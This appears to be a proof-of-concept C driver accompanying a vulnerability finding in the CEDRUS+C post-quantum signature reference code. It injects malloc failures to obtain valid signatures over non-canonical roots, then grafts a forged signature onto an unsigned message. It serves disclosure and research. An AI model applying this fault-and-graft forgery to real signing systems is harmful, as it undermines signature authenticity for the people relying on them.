/* sign-03 (CEDRUS+C): at SPX_N > 32 (384f/s, 512f/s) thash and prf_addr call the contest pseudoXOF and drop
 * its status (thash_sm3_simple.c:24-31, hash_sm3.c:29-36). One failed pseudoXOF allocation while the signer
 * builds a layer D-2 subtree leaves a stale node; crypto_sign_signature returns 0 with a valid signature whose
 * top-layer WOTS+C key has signed a non-canonical root. With ordinary signatures through the same top-layer
 * key, anyone grafts signatures on new messages (Castelnovi, Martinelli and Prest, PQCrypto 2018).
 * Adapted from the sign-11 driver for FORS+C and CEDRUS+C's signature layout; fault-injection approach as in
 * GitHub issue #305 (Bhabani Sankar Das, with AI assistance).
 *
 * Links the unmodified reference sources with -Wl,--wrap=malloc. While armed, allocation number k inside one
 * crypto_sign_signature call returns NULL (one fault per signature). Each trial runs in a forked child with
 * the DRNG re-seeded to the control's state, so the only difference from the control signature is the fault.
 * Usage: prog NPOS [JOBS]; FORGE=1 also grafts a signature on a message the victim never signed. */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <math.h>
#include <unistd.h>
#include <sys/wait.h>
#include <sys/mman.h>
#include "params.h"
#include "context.h"
#include "address.h"
#include "hash.h"
#include "thash.h"
#include "wots.h"
#include "utils.h"
#include "counters.h"
#include "fors.h"
#include "api.h"
#include "drng.h"
DRNG_ctx drng_algorithm;
void *__real_malloc(size_t);
static volatile int armed = 0, tracing = 0;
static long cnt = 0, fail_at = -1;
static long leafidx[1 << 14]; static long nleaf = 0;
#define LEAFSZ (SPX_N + SPX_ADDR_BYTES + SPX_WOTS_LEN * SPX_N + 4) /* pseudoXOF input copy for the WOTS pk hash */
void *__wrap_malloc(size_t n) {
    if (armed) { long i = cnt++; if (tracing && n == LEAFSZ && nleaf < (1 << 14)) leafidx[nleaf++] = i; if (i == fail_at) return NULL; }
    return __real_malloc(n);
}
static const unsigned char MSG0[33] = "CEDRUS+C thash fault witness 001";
static unsigned char MSG[33] = "CEDRUS+C thash fault witness 001";
static unsigned char pk[SPX_PK_BYTES], sk[SPX_SK_BYTES];
static void seed(int tag) { unsigned char s[48]; for (int i = 0; i < 48; i++) s[i] = (unsigned char)(tag * 131 + i * 7 + 1); init_random_number(&drng_algorithm, s, 48); }
static int H[SPX_D];
typedef struct { unsigned char root_in[SPX_N]; uint32_t leaf, leafd2; unsigned char wpk[SPX_WOTS_BYTES]; unsigned int x[SPX_WOTS_LEN]; int ok; } top_t;
/* Replays crypto_sign_verify (sign.c:181-275) and keeps what the top-layer WOTS+C key signed. */
static void replay(top_t *T, const unsigned char *sig, const unsigned char *m, size_t mlen) {
    spx_ctx ctx; unsigned char mhash[SPX_FORS_MSG_BYTES], wots_pk[SPX_WOTS_BYTES], root[SPX_N], leaf[SPX_N];
    uint64_t tree; uint32_t idx_leaf, counter, wots_addr[8] = {0}, tree_addr[8] = {0}, wots_pk_addr[8] = {0};
    memset(T, 0, sizeof *T);
    memcpy(ctx.pub_seed, pk, SPX_N); initialize_hash_function(&ctx);
    set_type(wots_addr, SPX_ADDR_TYPE_WOTS); set_type(tree_addr, SPX_ADDR_TYPE_HASHTREE); set_type(wots_pk_addr, SPX_ADDR_TYPE_WOTSPK);
    counter = get_fors_counter(sig);
    if (counter == 0 || hash_message(mhash, &tree, &idx_leaf, sig, pk, m, mlen, &ctx, &counter)) return;
    sig += SPX_N + COUNTER_SIZE;
    set_tree_addr(wots_addr, tree); set_keypair_addr(wots_addr, idx_leaf);
    fors_pk_from_sig(root, sig, mhash, &ctx, wots_addr); sig += SPX_FORS_BYTES;
    for (int i = 0; i < SPX_D; i++) {
        set_layer_addr(tree_addr, i); set_tree_addr(tree_addr, tree); copy_subtree_addr(wots_addr, tree_addr);
        set_keypair_addr(wots_addr, idx_leaf); copy_keypair_addr(wots_pk_addr, wots_addr);
        uint32_t c = get_wots_counter(sig, H[i]);
        if (i == SPX_D - 2) T->leafd2 = idx_leaf;
        if (i == SPX_D - 1) {
            uint32_t a[8] = {0}; unsigned char bm[SPX_N], dg[SPX_N];
            set_type(a, SPX_ADDR_TYPE_COMPRESS_WOTS); copy_keypair_addr(a, wots_addr);
            ull_to_bytes(((unsigned char *)a) + SPX_OFFSET_COUNTER, COUNTER_SIZE, c);
            thash_fin(dg, root, 1, &ctx, a, bm); chain_lengths(T->x, dg);
            memcpy(T->root_in, root, SPX_N); T->leaf = idx_leaf;
        }
        wots_pk_from_sig(wots_pk, sig, root, &ctx, wots_addr, c);
        if (i == SPX_D - 1) memcpy(T->wpk, wots_pk, SPX_WOTS_BYTES);
        sig += SPX_WOTS_BYTES;
        thash(leaf, wots_pk, SPX_WOTS_LEN, &ctx, wots_pk_addr);
        compute_root(root, leaf, idx_leaf, 0, sig, H[i], &ctx, tree_addr);
        sig += H[i] * SPX_N + COUNTER_SIZE;
        if (i + 1 < SPX_D) { idx_leaf = (tree & ((1 << H[i + 1]) - 1)); tree = tree >> H[i + 1]; }
    }
    T->ok = !memcmp(root, pk + SPX_N, SPX_N);
}
/* Exact probability, over a uniform digest, that a fresh counter passes the verifier (zero bits + checksum)
 * and every digit is >= mn[i], so the WOTS+C signature can be computed forward from disclosed chain values. */
static double graft_p(const unsigned int *mn) {
    int maxs = 0, nb = 0; for (int i = 0; i < SPX_WOTS_LEN; i++) { maxs += wots_w[i] - 1; nb += wots_wlog[i]; }
    int zlo = 8 * (SPX_N - 1), zhi = zlo + WOTS_ZERO_BITS, extra = 0; for (int b = zlo; b < zhi; b++) if (b >= nb) extra++;
    double *dp = calloc(maxs + 1, sizeof(double)), *nd = calloc(maxs + 1, sizeof(double)); dp[0] = 1; int pos = 0;
    for (int i = 0; i < SPX_WOTS_LEN; i++) {
        memset(nd, 0, (maxs + 1) * sizeof(double)); unsigned w = wots_w[i]; int lg = wots_wlog[i];
        for (unsigned v = mn[i]; v < w; v++) {
            int ok = 1; for (int bi = 0; bi < lg; bi++) { int b = pos + bi; if (b >= zlo && b < zhi && ((v >> (lg - 1 - bi)) & 1)) ok = 0; }
            if (ok) for (int s = 0; s + (int)v <= maxs; s++) if (dp[s] != 0) nd[s + v] += dp[s] / w;
        }
        memcpy(dp, nd, (maxs + 1) * sizeof(double)); pos += wots_wlog[i];
    }
    double p = dp[maxs - WANTED_CHECKSUM] * pow(2.0, -extra); free(dp); free(nd); return p;
}
int main(int argc, char **argv) {
    int npos = argc > 1 ? atoi(argv[1]) : 8, jobs = argc > 2 ? atoi(argv[2]) : 2;
    if (npos < 1 || npos > 60) npos = 8; if (jobs < 1) jobs = 1;
    int nk = SPX_FULL_HEIGHT - SPX_TREE_HEIGHT * SPX_D; for (int j = 0; j < SPX_D; j++) H[j] = j < nk ? SPX_TREE_HEIGHT + 1 : SPX_TREE_HEIGHT;
    static unsigned char ctl[SPX_BYTES]; size_t cl;
    seed(1); if (crypto_sign_keypair(pk, sk)) return 3;
    seed(5); tracing = 1; cnt = 0; armed = 1; int crc = crypto_sign_signature(ctl, &cl, MSG, sizeof MSG, sk); armed = 0; tracing = 0;
    long total = cnt;
    int cv = crc == 0 ? crypto_sign_verify(ctl, cl, MSG, sizeof MSG, pk) : -99;
    top_t C; replay(&C, ctl, MSG, sizeof MSG);
    long first = 0; for (int j = 0; j < SPX_D - 2; j++) first += 1L << H[j];
    long per = 1L << H[SPX_D - 2];
    printf("CEDRUS+C n=%d D=%d: control sign allocations=%ld, WOTS leaves seen=%ld (expect %ld), control verify=%d, top WOTS leaf=%u, layer %d signing leaf=%u\n",
           SPX_N, SPX_D, total, nleaf, first + per + (1L << H[SPX_D - 1]), cv, C.leaf, SPX_D - 2, C.leafd2);
    if (cv || !C.ok || nleaf != first + per + (1L << H[SPX_D - 1])) { printf("RESULT=SETUP_FAIL\n"); return 1; }
    size_t top_off = SPX_BYTES - (SPX_WOTS_BYTES + H[SPX_D - 1] * SPX_N + COUNTER_SIZE);
    unsigned int mn[SPX_WOTS_LEN]; memcpy(mn, C.x, sizeof mn);
    struct sh { int rc, vr, crash; long k, lf; unsigned char sig[SPX_BYTES]; } *S = mmap(0, (size_t)npos * sizeof *S, PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (S == MAP_FAILED) return 2;
    /* fault positions: npos leaves of the layer D-2 subtree other than its signing leaf; in each, the
     * allocation 1001 before the leaf's WOTS pk hash, which falls in that leaf's chain computations */
    for (int t = 0; t < npos; t++) {
        long l = (per * (long)t) / npos; if (l == (long)C.leafd2) l = (l + 1) % per;
        S[t].lf = l; S[t].k = leafidx[first + l] - 1001; S[t].rc = S[t].vr = -999; S[t].crash = 0;
    }
    for (int t0 = 0; t0 < npos; t0 += jobs) {
        pid_t pids[64]; int nb = 0;
        for (int t = t0; t < npos && t < t0 + jobs; t++) {
            pid_t p = fork();
            if (p == 0) { size_t sl; seed(5); cnt = 0; fail_at = S[t].k; armed = 1; S[t].rc = crypto_sign_signature(S[t].sig, &sl, MSG, sizeof MSG, sk); armed = 0;
                          S[t].vr = S[t].rc == 0 ? crypto_sign_verify(S[t].sig, sl, MSG, sizeof MSG, pk) : -99; _exit(0); }
            pids[nb++] = p;
        }
        for (int b = 0; b < nb; b++) { int st; waitpid(pids[b], &st, 0); if (!WIFEXITED(st)) S[t0 + b].crash = 1; }
    }
    int nvalid = 0;
    static unsigned char tops[64][SPX_WOTS_BYTES]; static unsigned int topx[64][SPX_WOTS_LEN]; int ntops = 0;
    memcpy(tops[0], ctl + top_off, SPX_WOTS_BYTES); memcpy(topx[0], C.x, sizeof C.x); ntops = 1;
    for (int t = 0; t < npos; t++) {
        if (S[t].crash) { printf("k=%ld crash\n", S[t].k); continue; }
        top_t F; replay(&F, S[t].sig, MSG, sizeof MSG);
        int topdiff = memcmp(S[t].sig + top_off, ctl + top_off, SPX_WOTS_BYTES) != 0;
        int sameots = F.leaf == C.leaf && !memcmp(F.wpk, C.wpk, SPX_WOTS_BYTES);
        int rootdiff = memcmp(F.root_in, C.root_in, SPX_N) != 0;
        int hit = S[t].rc == 0 && S[t].vr == 0 && sameots && rootdiff;
        printf("fault k=%ld (layer %d, leaf %ld): sign rc=%d verify=%d top WOTS bytes differ=%d same top WOTS key=%d signed root differs=%d",
               S[t].k, SPX_D - 2, S[t].lf, S[t].rc, S[t].vr, topdiff, sameots, rootdiff);
        if (hit) {
            unsigned int pair[SPX_WOTS_LEN]; for (int i = 0; i < SPX_WOTS_LEN; i++) { pair[i] = F.x[i] < C.x[i] ? F.x[i] : C.x[i]; if (F.x[i] < mn[i]) mn[i] = F.x[i]; }
            nvalid++; memcpy(tops[ntops], S[t].sig + top_off, SPX_WOTS_BYTES); memcpy(topx[ntops], F.x, sizeof F.x); ntops++;
            printf("  VALID+NONCANONICAL graft p(pair)=2^%.1f p(all %d so far)=2^%.1f\n", log2(graft_p(pair)), nvalid + 1, log2(graft_p(mn)));
        } else printf("\n");
    }
    unsigned int zero[SPX_WOTS_LEN] = {0};
    printf("honest counter search per-trial p=2^%.2f\n", log2(graft_p(zero)));
    if (getenv("FORGE") && nvalid) {
        /* Grafting: the attacker uses only pk and the published signatures above. Own sk' = (own sk_seed, own
         * sk_prf, victim pk); the candidate signer builds layers 0..D-2 under the victim's PK.seed. Messages are
         * tried until the path uses the victim's top-layer leaf; the top-layer block is then replaced by a WOTS+C
         * signature computed forward from the disclosed chain values, the victim's top-layer auth path, and a
         * ground counter. */
        static unsigned char skA[SPX_SK_BYTES], sA[SPX_BYTES], forged[SPX_BYTES]; unsigned char m2[33]; size_t sl;
        for (int i = 0; i < 2 * SPX_N; i++) skA[i] = (unsigned char)(0xA0 ^ (i * 29));
        memcpy(skA + 2 * SPX_N, pk, SPX_PK_BYTES);
        top_t A; int tries = 0;
        for (;;) { tries++; snprintf((char *)m2, sizeof m2, "attacker message number %08d", tries);
            seed(1000 + tries); if (crypto_sign_signature(sA, &sl, m2, sizeof m2, skA)) continue;
            replay(&A, sA, m2, sizeof m2);
            if (A.leaf == C.leaf) break; }
        int pre = crypto_sign_verify(sA, sl, m2, sizeof m2, pk);
        spx_ctx ctx; memcpy(ctx.pub_seed, pk, SPX_N);
        uint32_t a[8] = {0}; set_layer_addr(a, SPX_D - 1); set_tree_addr(a, 0); set_type(a, SPX_ADDR_TYPE_COMPRESS_WOTS); set_keypair_addr(a, C.leaf);
        unsigned char dg[SPX_N], bm[SPX_N]; unsigned int x[SPX_WOTS_LEN]; uint32_t c; unsigned long long trials = 0; int found = 0;
        uint32_t mask = (~0U << (8 - WOTS_ZERO_BITS));
        for (c = 1; c != 0; c++) { trials++;
            ull_to_bytes(((unsigned char *)a) + SPX_OFFSET_COUNTER, COUNTER_SIZE, c);
            thash_fin(dg, A.root_in, 1, &ctx, a, bm);
            if ((dg[SPX_N - 1] & mask) != 0) continue;
            if (chain_lengths(x, dg) != WANTED_CHECKSUM) continue;
            int ok = 1; for (int i = 0; i < SPX_WOTS_LEN; i++) if (x[i] < mn[i]) { ok = 0; break; }
            if (ok) { found = 1; break; } }
        printf("forge: own signature on attacker message after %d tries routes through top leaf %u; it verifies under the victim pk before grafting: %s\n",
               tries, C.leaf, pre == 0 ? "yes" : "no");
        if (!found) { printf("forge: no counter found\nRESULT=OK (forgery not completed)\n"); return 0; }
        printf("forge: counter %u found after %llu trials (2^%.1f)\n", c, trials, log2((double)trials));
        memcpy(forged, sA, SPX_BYTES);
        uint32_t w[8] = {0}; set_layer_addr(w, SPX_D - 1); set_tree_addr(w, 0); set_type(w, SPX_ADDR_TYPE_WOTS); set_keypair_addr(w, C.leaf);
        for (int i = 0; i < SPX_WOTS_LEN; i++) {
            int j = 0; while (topx[j][i] != mn[i]) j++;
            unsigned char v[SPX_N]; memcpy(v, tops[j] + i * SPX_N, SPX_N); set_chain_addr(w, i);
            for (unsigned k = mn[i]; k < x[i]; k++) { set_hash_addr(w, k); thash(v, v, 1, &ctx, w); }
            memcpy(forged + top_off + i * SPX_N, v, SPX_N); }
        memcpy(forged + top_off + SPX_WOTS_BYTES, ctl + top_off + SPX_WOTS_BYTES, H[SPX_D - 1] * SPX_N); /* victim auth path */
        save_wots_counter(c, forged + top_off, H[SPX_D - 1]);
        int fv = crypto_sign_verify(forged, SPX_BYTES, m2, sizeof m2, pk);
        int fo = crypto_sign_verify(forged, SPX_BYTES, MSG0, sizeof MSG0, pk);
        printf("forge: grafted signature on \"%s\" (never signed by the victim) verifies under the victim pk: %s; same bytes on the victim's message: %s\n",
               m2, fv == 0 ? "ACCEPT" : "reject", fo == 0 ? "ACCEPT" : "reject");
        if (fv == 0 && pre != 0 && fo != 0) printf("FORGERY=OK\n");
    }
    printf("RESULT=%s (%d of %d faults gave a valid signature over a non-canonical root)\n", nvalid ? "OK" : "NONE", nvalid, npos);
    return nvalid ? 0 : 1;
}
